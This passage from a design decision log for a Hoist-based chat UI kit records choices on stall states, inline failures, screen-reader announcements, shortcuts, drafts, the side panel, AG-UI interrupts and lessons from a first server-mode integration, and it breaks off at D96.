**Decision.** A reply is `stalled` after `ChatKit.defaults.stallAfterMs` (30 s) with no bytes,
heartbeats included. Its spinner and caret give way to "No response for 30s" in place, the status
region offers Refresh Status where it can (R1), and Stop stays. The next byte clears it with no
notice. With heartbeats but no events, a timeline shows P2's quiet state, which keeps its spinner.
D34's `idleTimeout` stays the hard failure and must be longer than `stallAfterMs`. A transport
reports each byte it reads, decoded or not, through a new activity callback on the step, so the
model sees heartbeats that never decode.

**Why.** Slow is not broken. A soft state tells the user early without ending a run that may still
answer. Today a heartbeat resets the transport's timer but never reaches the model.

## D64. A failure shows inline, and the next action sits above the composer

**Status.** Amended by [D120](#d120-a-replayed-failure-reads-as-the-same-failure-live).

**Decision.** The inline failed row in the reply records what happened, with Edit Prompt and Copy
Details. The composer's status region holds the thread's one next action. `ChatErrorBanner`, an
internal component, goes. A body-wide error uses Hoist's `ErrorMessage`.

- "Try Again" resends a turn. "Retry" re-fetches a part.
- A failure is retry-safe unless `RUN_ERROR.metadata.retrySafe` is false. In server mode, the kit's
  own `stalled` and `incomplete-stream` errors are not retry-safe. This amends D34 and D44 for
  server mode.
- A failure that is not retry-safe offers Refresh Status, which calls
  `ChatThreadsModel.reloadThreadAsync()`. Without a thread layer it offers Try Again with "It may
  still be running".
- A retry-safe error with `retryAfterSeconds` counts down and retries at zero, with Cancel.
- The model records feedback and undo failures in observables, and shows no toasts. Components
  render them inline.

**Why.** A failure shows once, at the smallest scope that holds it (P6). A resend that could run a
write twice needs the server's word that it is safe. A client-mode chat keeps its Try Again (R1).

## D65. One announcer for the chat

**Status.** Amended.

**Decision.** The message list is `role="log"` with `aria-live="off"`. A kit announcer renders two
hidden live regions, one polite and one assertive. The announcer reads a finished reply once: the
assistant, its tool count and time, then its first paragraph, cut at 300 characters. Polite
announcements wait at least 2 s apart and coalesce. Assertive ones never wait. Tokens, verb
changes, elapsed ticks and countdown seconds are never announced. A step that fails while a reply
runs is announced. Steps that succeed are not.

**Why.** A live region on the list reads every token. One announcer keeps announcements spaced and
in order across the list, the timeline and the composer.

Amended: the `announceSteps` setting, with its "Step N done" mode, is
gone.

## D66. The keyboard map, configurable

**Status.** Accepted.

**Decision.** `ChatKit.defaults.shortcuts` maps each action to a key combo, in the format of Hoist's
`useHotkeys`, or to null to drop it:

| Action | Default | Scope |
|---|---|---|
| `newChat` | `mod+shift+o` | Workspace or dock |
| `toggleDock` | `ctrl+.` | Page-wide, only while a dock exists |
| `openHelper` | `mod+i` | Focus inside a component with a helper |
| `focusComposer` | `/` | Focus outside a text field |
| `cycleRegions` | `f6`, Shift+F6 back | Workspace, dock or helper |
| `toggleSidebar` | null | Workspace |

Esc does one thing per press, scoped to the region with focus (H4). No shortcut ever approves,
applies or deletes.

**Why.** Browsers bind some of these keys, so each needs a remap or a way out (B3). Hoist's hotkeys
register keys but offer apps no remap, so the kit owns the map (H5).

## D67. Drafts persist in local storage

**Status.** Accepted.

**Decision.** The composer saves its draft text per thread, after each 500 ms pause, through
`XH.localStorageService`, which keys by app and user. Attachments stay in memory only. A restored
draft shows "Draft from 10:31 restored" with Discard. The draft goes when its message sends.
`ChatKit.defaults.drafts` is `'local'` or `'memory'`, default `'local'`. `ChatKit.clearLocalData()`
removes every kit key. Hoist has no logout hook, so an app calls it from its logout.

**Why.** A draft that survives a reload is the expected behavior (B6). Attachments are base64 in
memory, too large for local storage and too sensitive to leave on disk.

**Alternatives.** Server drafts. They follow the user across machines, but need a store method
that no backend offers.

## D68. The side panel is a request seam, with no viewer in the kit

**Status.** Amended by [D95](#d95-the-side-panel-has-no-back).

**Decision.** `ChatSidePanelModel` holds one open request at a time. A request is a discriminated
union: `{type: 'document', source, page?, passage?, citation?}`, `{type: 'table', artifactId, view}`
or `{type: 'chart', artifactId, view}`. Opening one replaces the last, and Back returns focus to the
element that opened it. Components reach it through `ChatSidePanelHost`, a narrow interface. The kit
renders tables and charts. An app supplies `documentRenderer` for documents. Without one, or without
room (788 px, P3), a document opens in a new tab with a toast. With no side panel, a table opens in
a dialog.

**Why.** A document viewer will land in hoist-react (A3). The kit owns only the chat side: the slot,
the request and Back.

## D69. A result table renders a preview inline and the Grid in the side panel

**Status.** Amended by [D156](#d156-every-completed-table-with-rows-expands): a result that fits the
preview has a full tier too.

**Decision.** `chatUiGrid` keeps its name and spec. Inline, it renders a plain HTML table of at most
8 rows and 6 columns, on Hoist's compact grid tokens. The footer always states what is hidden. View
Full Table opens one Hoist `Grid` in the side panel (D68), paged from the `ChatDataSource`. A result
that fits the preview gets no full tier. `ChatUiGrid.defaults` holds `previewRows`,
`previewColumns`, `pageSize` and `exportConfirmAbove`. `ChatUiChart.defaults` holds
`maxInlineSeries` and `maxInlinePoints`. This replaces the earlier inline grid.

**Why.** A long thread with many ag-Grid instances is heavy, and B1 makes the preview the inline
tier. Keeping the names keeps app catalogs working.

## D70. Feedback reasons and the inline form

**Status.** Accepted.

**Decision.** `ChatFeedbackConfig` gains `reasons?: string[]`, the optional toggles of the form, and
`ChatFeedbackSpec` gains `reasons?: string[]`. The comment form opens inline under the action bar,
never in a popover. With `requireComment`, a rating saves only with its comment. Without it, a
rating saves at once and the comment follows as an update. `commentOn` and `requireComment` keep
their defaults (R5). After a reload the rating comes back, and the comment and reasons do not.

**Why.** P6's form holds required text, an error state and a 380 px layout, which a popover cannot
keep through an outside click. Comment rules depend on the backend, so they stay config.

## D71. Suggestions fill the composer

**Status.** Accepted.

**Decision.** An empty-state suggestion fills the composer and never sends. Suggestions hide once
the input has text. Follow-up chips on a reply still send, with D17's tooltip.

**Why.** The user reads and can edit a prompt before it goes. A follow-up belongs to one reply and
is a quick action, so it keeps its one click.

## D72. Source kinds, favicons and fixed no-answer replies

**Status.** Accepted.

**Decision.** `ChatSourcePart` gains `sourceType: 'url' | 'document'`, default `'url'` when the part
has a URL. A document marker opens the side panel (D68). A URL marker pins its hover card. A
favicon in `metadata.favicon` follows the image policy (R9). The sources list follows marker order
and never renumbers (R19). A `data` part with `dataType` `xh.chat.noAnswer` renders the fixed
"not found" template, with no sources list and no Regenerate.

**Why.** Each keeps the part model of D2 and the image policy of D16, and gives P3 what it needs to
tell sources apart.

## D73. Helpers extend tool groups

**Status.** Withdrawn by [D80](#d80-component-helpers-leave-the-kit-for-v1).

**Decision.** `ChatToolGroup` gains optional members for the helper UI: `title`, `boundary()` for
the data boundary line, `isChangedSince(snapshot)` to retire Undo, `highlight(targets)` for the
change flash, and `docs`, the only pages an answer may cite. A helper's conversation lives in
memory for the life of its component (A2). `ChatAssistantModel` owns the chat. A desktop button and
a container dock inside the component at 740 px or wider, else open as a popover. A tool that
removes something asks first (R11). Several changes from one turn share one card and one Undo,
under D48.

**Why.** Tool groups already hold the tools, the context and the undo (D48, D51). Optional members
add what P7 draws, with no second adapter type.

## D74. Thread list additions

**Status.** Amended by [D91](#d91-choices-made-in-building-d90).

**Decision.** `ChatThreadSummary` gains `lastRunEnd?: 'complete' | 'interrupted' | 'failed'` and
`lastRunReason?`. The thread layer tracks "finished away" per session. A store declares whether its
search covers message text, with `searchesMessages`, and returns `snippet` per match. Otherwise
the list says "Searching titles". A route-selected thread that the store reports missing is "not
found" (R14). Sidebar width and its collapsed state persist through `persistWith`.

**Why.** Each row state in P5 needs one field the summary lacks. Search falls back to titles for a
backend that cannot search messages.

**Update.** The store's `searchesMessages`, the summary's `snippet` and "Searching titles" shipped
after review 6. The thread list is a one-level tree grid rather than a listbox, as its rows hold
buttons. "Thread not found" waits on the threads model learning that a store reported a thread
missing. It is marked with a TODO in `ChatWorkspace`.

## D75. Small API additions the specs need

**Status.** Accepted.

**Decision.**

- `approveToolCallAsync(id, reason?)`, as `denyToolCallAsync()` already takes one (P2).
- `ChatModelConfig.dataRefreshedAt`, a function that returns the app's last data refresh, for the
  stale reply warning (P1).
- The reducer flags a text part that `xh.chat.textReplace` shortened, so the view can hold the old
  text as "Revising" (P6).
- `ChatComposerHost` gains optional members for the status region (D64).

**Why.** Each fills a gap between the specs and the model, without a change to an existing
contract.

## D76. The design reconciliation is adopted, with the owner to confirm

**Status.** Accepted.

**Decision.** The design handoff is the authority on visual design and interaction, not on
implementation, API shape or core behavior. A reconciliation lists 28 conflicts between the handoff
and the repo, or within the handoff, each with a recommended resolution. The build follows every
recommendation (R1 to R20, H1 to H8), and D58 to D75 record the ones that change the API or
conventions. Anselm confirms or changes them after the fact. A change to one updates the matching
decision.

**Why.** Work went ahead with the design brief as guidance and the repo in charge of code. Each
recommendation keeps a repo contract unless the design is clearly better for users.

## D77. Feedback settings for strict backends, and Allow for approvals

**Status.** Accepted.

**Decision.** `ChatFeedbackConfig` gains `clearable` (default true) and `maxCommentLength` (default
1,000). With `clearable` false, the kit offers no way to clear a rating, and
`submitFeedbackAsync()` throws for a null one. A failed submit that the server rejects (HTTP 400,
413 or 422) shows the server's message with no Retry; any other failure keeps the comment and
offers Retry. Approval buttons read Allow and Deny, Allow first, each with an optional reason.

**Why.** Real feedback backends differ: one cannot clear a rating, and one cuts comments at its
own length. A retry of a rejected comment would fail the same way. Allow and Deny match the
design's approval controls (P6).

## D78. Choices in the activity timeline

**Status.** Amended by [D92](#d92-the-showcase-features-what-stays).

**Decision.** `ChatToolSpec.display` takes the full D23 enum: `card` (default), `inline`,
`timeline`, `answer`, `pinned` and `hidden`. `timeline` calls and sub-agent parts form one
timeline block per run of them. Text and reasoning fold into the block only when another
timeline call follows. A `card`, `inline` or `answer` call ends the block. Sub-agents are modeled
minimally: AG-UI `SUBAGENT_STARTED` becomes a data part of type `xh.chat.subagent`, keyed by its
run id, that `SUBAGENT_FINISHED` and `SUBAGENT_ERROR` close, and a tool call carries the
`subagentRunId` it belongs to. A call made by a sub-agent defaults to `timeline`. Tool call parts
record `startedAt` and `endedAt` for durations. Where the spec leaves a rule open, the kit counts
a later call with the same tool, input and sub-agent as a retry, and applies the narrow layout
below 480px. Reconnect markers, server stages and server narration marks wait for a transport
`reconnect` and backend signals.

**Why.** It builds P2 on events AG-UI already defines, with no backend capability the kit cannot
see. The approval and question panels are shared with the tool call card, and the composer's
status region announces a paused turn, so the timeline does not announce it again (D65).

## D79. Choices in the component helper

**Status.** Withdrawn by [D80](#d80-component-helpers-leave-the-kit-for-v1).

**Decision.** `ChatAssistantModel` (in `assist/`) owns one in-memory `ChatModel` for a component,
built from one or more tool groups, with a system prompt that keeps the helper to its component
and its `docs`. Its conversation lives and dies with the component (A2). Without a transport it
uses `XH.chatService.createTransport()`, and with no backend the button does not render.
`ChatToolGroup` gains optional `title`, `kind`, `intro`, `boundary()`, `snapshot()`,
`isChangedSince()`, `highlight()` and `docs` (D73 plus `snapshot`, which `isChangedSince` needs).
`chatToolResult()` takes `targets`, the parts of the component a call changed, for Show and the
change flash. A reply's Undo retires once `isChangedSince()` reports a hand edit, through a
`ChatUndoGuard` found in model context. Change lines are one line per call, and Undo stays in the
reply's action bar under D48. The desktop container docks the helper in the component at 740px
or wider, and opens a popover below that. Only one popover helper is open per page. Removals ask
first, and `views` is no longer a default capability (R11).

**Why.** It reuses the tool groups, context providers and undo the kit already has (D48, D51),
and keeps `assist/` platform-neutral. One line per call keeps D48's single undoable reply exact.

**Alternatives.** P7's framed change card with its own Undo. It would need changes to the model
and the timeline for a second undo path.

## D80. Component helpers leave the kit for v1

**Status.** Accepted.

**Decision.** The kit ships no component helper. `assist/`, `desktop/assist/` and
`desktop/cmp/assist/` are removed: `ChatAssistantModel`, `ChatToolGroup`, `gridTools`,
`dashCanvasTools`, the helper's button, container and data boundary line, and the
`--xh-chat-helper-*` and `--xh-chat-boundary-*` variables. The core seams only a helper used go
too: `targets` on `chatToolResult()`, `ChatUndoGuard` and the `openHelper` shortcut. This
withdraws D51, D73 and D79. The general seams stay: client tools, approvals, inline tool display,
context providers, per-tool undo and `undoTurnAsync()` (D48, D49).

**Why.** The helper was a use case to test the kit's primitives against, not a v1 deliverable. The
build showed that an app can make one from the primitives that stay. The code and its plan are kept
on the `archive/helpers` branch.

## D81. `ChatService` leaves the kit

**Status.** Accepted.

**Decision.** The kit ships no `ChatService` and reads no `chatConfig` soft config. `svc/` is
removed. This withdraws D50 and the service half of D24. `ChatCompletionsCodec` stays.

**Why.** Its only caller was the component helper, removed by D80. An app builds its transport
in a line or two, with the codec its server relays.

## D82. A narrow interface needs a second implementer

**Status.** Accepted.

**Refined** by [D89](#d89-the-kit-is-built-from-swappable-subsystems).

**Decision.** This refines D57. A component depends on a narrow interface only where a second
implementer really exists. Otherwise it takes `ChatModel`. By that test, the four host
interfaces come out as follows.

- `ChatComposerHost` stays, trimmed to `isBusy`, `sendAsync`, `messages` and
  `sendBlockedReason`. A prompt box that sends elsewhere, such as an app's "Ask the assistant"
  search, is a real second implementer.
- `ChatThreadListHost` stays by judgment, not by the test. `ChatThreadsModel` is its only
  implementer today. An inbox-like list over the app's own threads is a likely second, and the
  interface is cheap to keep. Revisit it if none appears.
- `ChatSidePanelHost` stays. It is a request-dispatch seam that a workspace or an app's own panel
  can implement.
- `ChatMessageListHost` gives way to `ChatTranscript`: `messages`, `dataRenderers` and `catalog`.
  Its only implementer was `ChatModel`. Streaming, approvals, feedback and undo need the turn
  loop, so the one real second case is a read-only transcript, such as an admin's chat log.
  Interactive children take the `ChatModel`, and show only when the host is one - see
  `isChatModel()`.

`createChatRunRequest()` and the public `ChatStreamReducer` stay. They are the headless engine
layer, with real uses in tests and services.

**Why.** `ChatMessageListHost` had about 25 members, nearly all optional, and one implementer. Its
children guarded each action with `host.x?.()` before they could act. An interface that nothing
else implements costs its readers and buys no reuse.

**Next.** `ChatModel` has about 1,960 lines and 87 public members. Split it into managed
sub-models - feedback, undo, the server-mode run lifecycle and thread binding - that components
bind with `uses()`, the way `GridModel` composes its parts. That gives the layers real seams
without more host interfaces. It is a large refactor that the first integration does not need,
so it waits until that integration ships, unless the integration shows a concrete need first.

**Alternatives.** Keep `ChatMessageListHost` for symmetry with the other hosts. It would keep the
guards, and the optional members no app implements.

## D83. Edit and Regenerate can be turned off

**Status.** Superseded by [D108](#d108-try-again-can-be-turned-off-too).

**Decision.** `ChatModel` gains `@bindable` `allowEdit` and `allowRegenerate`, default true from
config. While false, the message views hide Edit, Edit Prompt and Edit Question, or Regenerate,
and `editMessageAsync()` or `regenerateAsync()` logs a warning and does nothing. Try Again and
`retryAsync()` are unchanged - until D108.

**Why.** An agent service whose history only grows cannot re-run from an edited message or replace a
reply. Some backends work this way: they only append to a session. The settings are bindable, so an
app can change them per agent.

**Alternatives.** Flags on `ChatThreadStore` that the threads model applies to each chat. An app
already sets both in `createChatModel`, so the flags would add surface for no new capability.

## D84. Build on the official AG-UI packages at the protocol layer

**Status.** Accepted.

**Decision.** The kit takes its AG-UI event and request types from `@ag-ui/core`. `AgUiCodec`
runs `@ag-ui/client`'s enforcement, chunk expansion and sequence verification on every AG-UI
stream, with no switch to turn them off. A malformed stream fails the turn, as AG-UI 1.0
requires. RxJS, which the checks need, stays inside one internal module. The kit keeps its own
message model, reducer and Hoist-integrated transports. It does not let the client's agent
classes own a conversation, and does not use `HttpAgent`. The interrupt and shared state work
uses the client's interrupt helpers and its JSON Patch support. The official conformance suite
runs in CI. This supersedes D4's choice of no runtime dependency.

**Why.** Hoist builds on curated libraries, and writes its own only with good reason. The checks
hold about 3,000 lines of spec logic that the official TypeScript client maintains and the
conformance suite tests. A spike on 2026-10-17 measured them:

- They raised the kit from 30 to 51 of the 61 conformance fixtures that apply to it.
- They cost about 11 ms for a 2,000-token reply, and 63 KB gzipped, a small share of a Hoist app.
- They fit inside the codec's decoder, with no change to the transports or the API.

The client's agent classes deep-copy their message list on every event, which cost 0.2 to 1.1
seconds per reply on long threads. Their plain messages also cannot carry the kit's parts.
Front ends outside CopilotKit make the same split: the official types and checks, with their own
message handling.

**Costs.** RxJS and a copy of Zod 3 in app bundles, until upstream moves to Zod 4. Upgrades on
CopilotKit's release cadence. The checks warn through the console, not Hoist's logging.

**Alternatives.** Keep the kit's own handling, and track the spec by hand with the suite as a
check. Take only the types, as TanStack AI does, which leaves the strictness rules to write.

## D85. AG-UI requests carry the whole history the chat holds

**Status.** Accepted.

**Decision.** `AgUiCodec` sends every message the chat holds as `messages`, in both history
modes. A request that carries only the new messages becomes an opt-in, which the docs mark as
outside the spec, for a backend that needs it. A tool result always travels with the assistant
message that called the tool. This amends D19 for AG-UI requests.

**Why.** AG-UI 1.0 says the agent "MUST treat it as the complete history it is being shown", and
has no delta mode. Adapters that keep state, such as LangGraph, ADK and Mastra, merge by message
id, so the whole history works with them. Adapters that keep none, the default for Pydantic AI
and Microsoft Agent Framework, lose all context when sent only the new messages. CopilotKit sends
the whole thread. Mastra calls a tool again if its result arrives without the call. Upstream
issues ask for a delta mode, with no ruling yet.

**Cost.** Larger requests on long threads. A paged thread sends only the pages it has loaded.

## D86. Interrupts use standard AG-UI only

**Status.** Accepted.

**Decision.** A server agent asks the user a question, or asks to run a tool, through the AG-UI 1.0
`interrupt` outcome on `RUN_FINISHED`. The kit answers in the next run's `resume` list. The
`xh.chat.interrupt` event of D29 is dropped. A LangGraph agent turns on its adapter's
`emitInterruptOutcome` setting. The kit renders a `responseSchema` that is a flat object of simple
fields as a Hoist form, and offers Decline for any other schema. A question with no schema gets a
text box. A new message declines the open questions. This amends D29.

**Why.** The interrupt outcome is standard AG-UI 1.0, and the official client has helpers for it.
Any backend that can send a custom event can send the standard outcome as easily, so the kit's own
event bought nothing. LangGraph's legacy channel is undocumented. AG-UI leaves the answer schema
unbounded, so which schemas render as a form is the kit's call.

## D87. Choices in the AG-UI protocol layer

**Status.** Accepted.

**Decision.** The kit's event types extend the official `@ag-ui/core` types. Each widens `type`
from the enum member to its string, so app code that writes `{type: 'RUN_STARTED'}` compiles.
`AgUiCodec` checks each request with the client's `enforceOutgoingInput()` as well as each stream.
A rejected stream fails the turn with a `ChatRunError` coded `invalid-stream`, and a rejected
request with one coded `invalid-request`. A thrown `ChatRunError` records its code on the reply.
In server mode, `invalid-stream` is not retry-safe. The chat reads a stream to its end after
`RUN_ERROR`, and a `RUN_STARTED` after the error starts a new run that clears it. Text and reasoning parts keep the server's
AG-UI message id as `serverId`, and tool calls keep `parentServerId` and `resultServerId`.
`AgUiCodec` sends each message back with the server's id, grouped as the official client
assembles them. A tool call with no parent id joins the step's last assistant message, as the
kit grouped calls before. The opt-in for new messages only is `AgUiCodecConfig.newMessagesOnly`,
for server mode. The conformance suite runs in `pnpm test`, against a committed list of gaps.

**Why.** Apps tell failures apart by code, and AG-UI separates a client's rejection from a run's own
error. A rejected stream is a backend bug, so Hoist still reports it. Under D85, an adapter that
merges by id, such as LangGraph's, would add duplicates if the kit sent its own ids for server
messages. The message ids came forward for that reason. The official client gives a call with no
parent id a message of its own. No fixture covers that case, and keeping the call with its text
suits the model APIs that stateless adapters relay to.

## D88. Choices in AG-UI interrupts

**Status.** Accepted.

**Decision.** `ChatModel` holds the thread's open interrupts, as the official client's
`pendingInterrupts` does. Each interrupt outcome replaces the set, and any other `RUN_FINISHED`
clears it. Every request on the thread covers the set until a run that carried it finishes. A new
turn or a stop declines what has no response, and a stopped resume declines its answers too. The
user answers with `answerInterrupt()` and `declineInterrupt()`, and sends with
`submitInterruptsAsync()`. A lone question submits as soon as it is answered. Several end in a
review step. The request field is `resume`, after AG-UI, and the reserved reattach method is
`ChatTransport.reconnect()`. A server call an interrupted run leaves open is marked `awaitsResume`,
never gets a result from the chat, and goes back with no tool message. An approval follows the shape
its `responseSchema` asks for, or sends `{approved}`. The answer form covers a flat object of simple
fields, a string enum and a boolean, after reading Pydantic's local `$ref`s and nullable fields.
This builds on D86.

**Why.** AG-UI requires the next run to cover every interrupt of the last interrupted run.
Retry and regenerate discard the reply that raised them, so the set cannot live only on the reply.
Adapters disagree on how to approve, so the schema decides. A server call with a result from the
chat would contradict the server's own record. A waiting sub-agent ends as `error` when its reply
closes, so the timeline never shows it waiting forever.

## D89. The kit is built from swappable subsystems

**Status.** Accepted.

**Decision.** This refines D57 and D82. The kit is a set of subsystems. Each one is a complete
component and model pair: threads (`ChatThreadsModel` and `chatThreadList`), the conversation
(`ChatModel` and `chatPanel`), the side panel (`ChatSidePanelModel` and `chatSidePanel`), and the
workspace that composes them. The built-ins fit each other with no setup. The seams sit between
subsystems, each a small contract that the built-in meets. An app can swap one subsystem for a
model of its own and keep the rest. No interface sits inside a subsystem, and none mirrors a
whole class.

Two seams follow from this:

- **Threads and the active chat.** `ChatThreadsModel` talks to the chat of the open thread through
  a contract of about five members: the thread it shows, whether a reply runs, whether it waits on
  the user, load a thread's history, and detach. `ChatModel` meets it. The wiring that the threads
  model now pushes into `ChatModel` (feedback, the status refresh, scope and drafts per thread)
  moves into `ChatModel`'s own thread binding, the sub-model D82 planned.
- **The workspace and the conversation view.** `ChatWorkspace` takes the app's own conversation
  view in place of `chatPanel`.

`ChatThreadListHost` goes. The thread list and `ChatThreadsModel` are a pair, and the swap point is
the chat behind the model, not the model behind the list. `ChatSidePanelHost` stays, as the side
panel's seam.

**Why.** An app that runs its conversation on another library may not move it to the kit. It can
still show its threads and the chrome around them in Hoist, with the kit's thread list and its model
whole, and a small chat model that delegates to that library. The thread list is generic UI that
users know well. Seams between subsystems give that kind of app a real path. Interfaces inside a
subsystem gave none: `ChatMessageListHost` mirrored `ChatModel` with about 25 optional members and
no second implementer (D82).

**Next.** Build both seams when that app or another is ready to use them. Today's cuts already
shrink the threads-to-chat contract, as paging and the one-reply-at-a-time setting leave.

**Alternatives.** Keep `ChatThreadListHost`, so an app writes its own threads model behind the
kit's list. The app would rebuild backend loading, optimistic rename and delete, routing and
recency groups for each use.

## D90. The chat UI layer is cut back to its consumers

**Status.** Amended by [D144](#d144-citation-markers-read-ranges): citation ranges are back.

**Decision.** Anselm walked review 7 and made a call on each feature of the chat UI layer:

- **Cut:** pins, thread list paging and history paging, `allowConcurrentTurns`, the restore of the
  selected thread after a reload, `dataRefreshedAt`, `shortcuts.toggleDock`, the composer pill's
  `status` and `readonly`, feedback `reasons` and comments on a thumbs up, `ChatThreadListHost`
  (D89), and the thread create call. A transport for a backend that mints thread ids creates the
  thread on its first request and reports the id on `RUN_STARTED` (D39). Citation ranges, web
  citation pinning and source favicons go too.
- **Kept, with changes:** the deep link `route`, with the missing "not found" view built. The
  markdown table cap, with a configurable limit that defaults to 100 rows. Citation grouping,
  labeled "N sources" when the numbers are not consecutive. "Ended early" thread rows, which the
  kit also sets from its own chats. Local drafts, cleared when their thread is deleted.
- **Simplified:** the workspace keeps one saved width per panel. `ChatToolDisplay` folds `answer`
  into `inline`.
- **Kept as built:** the side panel, the status vocabulary and the shortcuts.

The design reconciliation changes to match: R5, R9 and H7 change, R14 is built, and B3 and B6
settle as built.

**Why.** Much of the layer came from a design brief that aimed at every use case at once, and from
apps the kit does not serve. A feature stays if a consumer in hand needs it or if it shows the
direction of chat UI. When the conversation model already holds a state, the UI that shows it is
cheap, so it stays.

## D91. Choices made in building D90

**Status.** Accepted.

**Decision.** Building the D90 calls settled these points of API and behavior. This amends D74.

- **Feedback comments.** `ChatFeedbackConfig.commentOn` gives way to `allowComment`, default true.
  A thumbs down opens the comment form, and a saved rating offers "Add a comment".
  `requireComment` applies to a thumbs down. The comment being typed lives on the chat, in
  `ChatModel.feedbackDrafts`, with its sending state and error, so a redraw of the message list
  keeps the form as it was. The threads model keeps these drafts across a thread switch for the
  session, and matches each to its message by the kit's id or the server's.
- **Table cap.** The row limit is `ChatKit.defaults.markdownTableMaxRows`, default 100. The same
  table renders in replies, reasoning, tool output and the timeline, so one kit-wide setting
  covers them all.
- **A missing thread.** A store's load that fails with a 404 means the thread is not found, and the
  workspace shows "Thread not found" with New Chat and blocks sends. An empty page means an empty
  thread. `ChatThreadsModel.isThreadNotFound` reports it.
- **The route.** A thread's id goes into the route only once the backend has the thread: once the
  store lists it, or once its first run starts. A run has started when its reply has content, is
  paused for the user, or the server reported the run. A new chat keeps the base route, so a reload
  before the first send, or after a first send that never reached the server, opens a new chat.
- **"Ended early" rows.** `ChatThreadsModel.endedEarlyThreads` holds them. A background turn that
  fails, or that the server interrupts or cancels, marks its thread for the session. The store's
  `lastRunEnd` marks a thread with no open chat, but only if the thread changed since the user
  last saw it. A chat with a session mark stays open until the user opens its thread, so the
  failed turn and its Retry show even when the backend does not store failed runs.
- **Workspace widths.** The sidebar keeps its modes by window width: full, rail or popover. Each
  panel keeps one saved width, clamped so the conversation keeps its minimum width. Each resizable
  panel sits beside the conversation, as Hoist's panel resizing requires.
- **Paging.** Only an optional `nextCursor` on `ChatMessagePage` remains. The kit ignores it.
- **`LocalChatThreadStore`** lives in `test/support/`. The package check fails if a shipped file
  imports test support.

**Why.** Each choice is the simplest one that keeps the behavior D90 asked for. The route rule
fixes a bug the cuts exposed: the workspace opens a new chat on load, and its id went into the URL
before the backend knew it.

## D92. The showcase features: what stays

**Status.** Accepted.

**Decision.** Anselm walked the "Keep, and give it a showcase" section of review 7.

- **Activity timeline.** Keep the summary row, the list of steps, nested sub-agents (AG-UI's
  `parentSubagentRunId`), retry detection and the quiet state. Drop the plan read from a tool's
  output, with the `pinned` display, and the timeline's own question and choice buttons. An app
  that wants a plan renders it with the tool's `renderer`, or with a data renderer for an AG-UI
  activity. A browser tool that asks the user answers through its own `renderer` or card. A server
  agent asks through AG-UI interrupts. While an interactive call waits for an answer, its card
  shows under the timeline line, as an approval does. The timeline reads no answers or results
  from guessed fields: a result shows as text, or else as JSON.
- **Undo.** Remove per-tool undo: `ChatToolResult.undo`, `ChatModel.undoTurnAsync()` and the rest.
  Add nothing in its place until a clear spec exists to follow.
- **Interrupt panels.** Keep as built: one question at a time, then a review step, as Claude Code
  does.
- **Tool approval, reasoning, code blocks, attachments and the error boundary.** Keep as built.
- **Weather V2.** Its dashboard tools use `display: 'timeline'`, so a build reads as one line that
  opens into its steps.

This supersedes D48, and amends D23 and D78.

**Why.** The plan and the question buttons read guessed field names, with no spec to conform to,
and AG-UI's interrupts already cover questions. Undo reverted only the tools that opted in, so a
reply could be partly undone, and it could skip a newer change to undo an older one. No chat kit
or agent protocol defines tool undo. Agent products that offer it use checkpoints that the app
owns.

## D93. Lessons from the first real server-mode integration

**Status.** Accepted.

**Decision.** The first app to ship on the kit calls its agent backend straight from the browser,
with a server-owned conversation. Its first live calls taught the kit the following:

- **No sources is not always "not found".** The backend marks every reply with no sources the same
  way, a greeting included. The fixed `xh.chat.noAnswer` reply fits only a backend that reports a
  search that found nothing apart from a reply with no search. `core/README.md` now says so.
- **Cross-origin calls need Hoist's extras turned off.** Hoist sends cookies, and can send
  `X-Correlation-ID` and `traceparent`, on every request. A backend's CORS rules may reject each
  one. The HTTP transports now take `fetchOpts` and `correlationId`, and an app drops
  `traceparent` with a null header. A dev server proxy hides all of this, so test the real origin.
- **Some backends batch their stream.** This one sends headers at once, then goes silent for many
  seconds, then sends every chunk at once. The reply shows its thinking state for the wait, and the
  stall cue at 30 seconds does not fire. No change. Keep `stallAfterMs` above a backend's longest
  silence.
- **Markers are not sequential.** One answer cites `[1]`, `[2]` and `[15]`. The kit matches a
  marker to its source by `marker`, and never renumbers to close a gap, as its specs require.
- **The turn id works as an idempotency key.** Resending a finished turn's key replays its answer
  once, with no new model run.
- **A source's number is not a marker in the text.** The backend numbers each source, but writes
  no `[n]` in its answer. The sources list carries the numbers. `desktop/cmp/chat/README.md` now
  says so.
- **The document seam fits a plain viewer.** A viewer that shows a PDF in an iframe, and cannot find
  a passage, It reports `opening`, then `notLocated`, and the side panel adds the status strip and
  Copy Excerpt. Back, focus return and deep links needed no app code.
- **A reload opens a new chat.** `ChatWorkspaceModel` starts a new thread when none is selected,
  as `desktop/cmp/workspace/README.md` says. This app accepts it. Another app may expect its last
  thread back. Revisit if one asks.
- **Symbol tools miss the kit.** Hoist's MCP server serves the kit's docs, but its symbol tools
  cover `@xh/hoist` only, so an agent reads the kit's source for exact types. Symbol lookup for
  companion libraries is a hoist-react ask.

**Why.** These came from real traffic, not from a spec or an emulator. They confirm the
server-mode design, and they add two transport options and two doc rules.

## D94. One column width, with no separate cap on prose

**Status.** Accepted.

**Decision.** The conversation is one centered column, and its cap is the only width limit by
default. `--xh-chat-column-max-width` drops from 1,100px to 808px: 768px of content plus the side
padding. `--xh-chat-prose-max-width` defaults to `none`, so markdown text, tables, code, cards, the
divider above the sources and the sources rows all share one edge. An app that wants narrower
text sets the prose variable. This amends the width values of D58.

**Why.** In a wide workspace, text wrapped at 640px while rules, rows and tables ran to the 1,100px
column, which read as a mistake. The common chat UIs cap one container instead. Gemini's
conversation container is about 760px to 768px (48rem), and the userstyles that widen it, and
ChatGPT's thread, raise one `max-width` that the text follows. We did not verify Claude.ai's or
Copilot's widths.

**Alternatives.** Keep two caps, and align the rules and rows to the prose cap. That leaves a
second, narrower edge inside the column for tables and cards.

## D95. The side panel has no Back

**Status.** Accepted.

**Decision.** The side panel drops its Back button, its Alt+Left shortcut, and
`ChatSidePanelModel.back()` and `canGoBack`. Close, or Esc in the panel, closes it and returns focus
to the citation or card that opened it. A document frame shows a toolbar only for the page, once
the viewer reports one. This amends D68.

**Why.** Back came from an earlier source viewer, a modal over the chat, where Back dismissed the
modal. Our viewer is a side panel beside the chat, which holds one request and no history. Back only
focused the citation and left the panel open. The citation was nearly always in view already, and a
pointer click shows no focus ring, so Back seemed to do nothing. The side panels in our prior-art
notes, Claude's artifacts and ChatGPT's canvas, have no such control.

**Alternatives.** Flash the citation when Back lands on it, hide Back while the citation is in
view, or relabel it. Each keeps a control that promises navigation the panel does not have.

## D96. The thread layer reaches its conversation through `ChatConversation`

**Status.** Accepted.

**Decision.** This builds the two seams of D89. `ChatThreadsModel` sees each open thread through
